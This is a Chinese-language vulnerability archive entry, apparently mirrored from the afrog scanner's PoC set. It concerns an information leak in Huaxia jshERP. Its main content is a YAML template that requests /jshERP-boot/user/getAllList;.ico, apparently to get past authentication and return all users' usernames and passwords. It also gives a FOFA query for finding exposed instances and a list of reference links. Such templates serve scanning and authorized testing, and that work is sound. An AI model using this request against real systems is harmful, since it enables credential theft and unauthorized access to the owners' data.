---
title: 'huaxia-jsherp-info-leak: 华夏 ERP 信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: huaxia jsherp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huaxia-jsherp-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/mxUbmxrTRS7SJkQLG1OwkwuEEj52Kuz8hNUy1_Uep88V9L0cmRw-0AXf3pGi0Iw9uqy6NncHIJnz7gzUasMy8-eknGz0bl5jmw
references:
- https://stack.chaitin.com/poc/detail/1033
- https://blog.csdn.net/qq_36618918/article/details/135152304
- https://zhuanlan.zhihu.com/p/637697219
- https://www.ihonker.com/thread-32476-1-1.html
- https://www.cnblogs.com/bokexiLu/p/18766204
- https://cloud.tencent.com/developer/article/2309744
- https://stack.chaitin.com/vuldb/detail/4a1a1b49-dc89-4fa3-843b-7bb2469709e1
- https://blog.csdn.net/qq_17754023/article/details/131340697
- https://xilitter.github.io/2024/04/30/java%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1-%E5%8D%8E%E5%A4%8FERP-v2-3/index.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/jshERP/jshERP%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-61849
- https://blog.csdn.net/weixin_43167326/article/details/135713839
- https://avd.aliyun.com/detail?id=AVD-2024-24000
---

# huaxia-jsherp-info-leak: 华夏 ERP 信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mxUbmxrTRS7SJkQLG1OwkwuEEj52Kuz8hNUy1_Uep88V9L0cmRw-0AXf3pGi0Iw9uqy6NncHIJnz7gzUasMy8-eknGz0bl5jmw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：huaxia jsherp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="jshERP"

## PoC

```yaml
id: huaxia-jsherp-info-leak

info:
  name: 华夏 ERP 信息泄露
  author: lei_sec
  severity: high
  verified: true
  description: |-
    fofa: body="jshERP"
  tags: huaxia,jsherp,info-leak
  created: 2025/08/20

rules:
  r0:
    request:
      method: GET
      path: /jshERP-boot/user/getAllList;.ico
    expression: response.status == 200 && response.body.bcontains(b'"code":') && response.body.bcontains(b'"data":') && response.body.bcontains(b'"userList":') && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":')
expression: r0()
```

独立文件：[`pocs/2025/2025_huaxia-jsherp-info-leak-华夏-erp-信息泄露.yaml`](../../pocs/2025/2025_huaxia-jsherp-info-leak-华夏-erp-信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huaxia-jsherp-info-leak.yaml
- https://stack.chaitin.com/poc/detail/1033
- https://blog.csdn.net/qq_36618918/article/details/135152304
- https://zhuanlan.zhihu.com/p/637697219
- https://www.ihonker.com/thread-32476-1-1.html
- https://www.cnblogs.com/bokexiLu/p/18766204
- https://cloud.tencent.com/developer/article/2309744
- https://stack.chaitin.com/vuldb/detail/4a1a1b49-dc89-4fa3-843b-7bb2469709e1
- https://blog.csdn.net/qq_17754023/article/details/131340697
- https://xilitter.github.io/2024/04/30/java%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1-%E5%8D%8E%E5%A4%8FERP-v2-3/index.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/jshERP/jshERP%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-61849
- https://blog.csdn.net/weixin_43167326/article/details/135713839
- https://avd.aliyun.com/detail?id=AVD-2024-24000
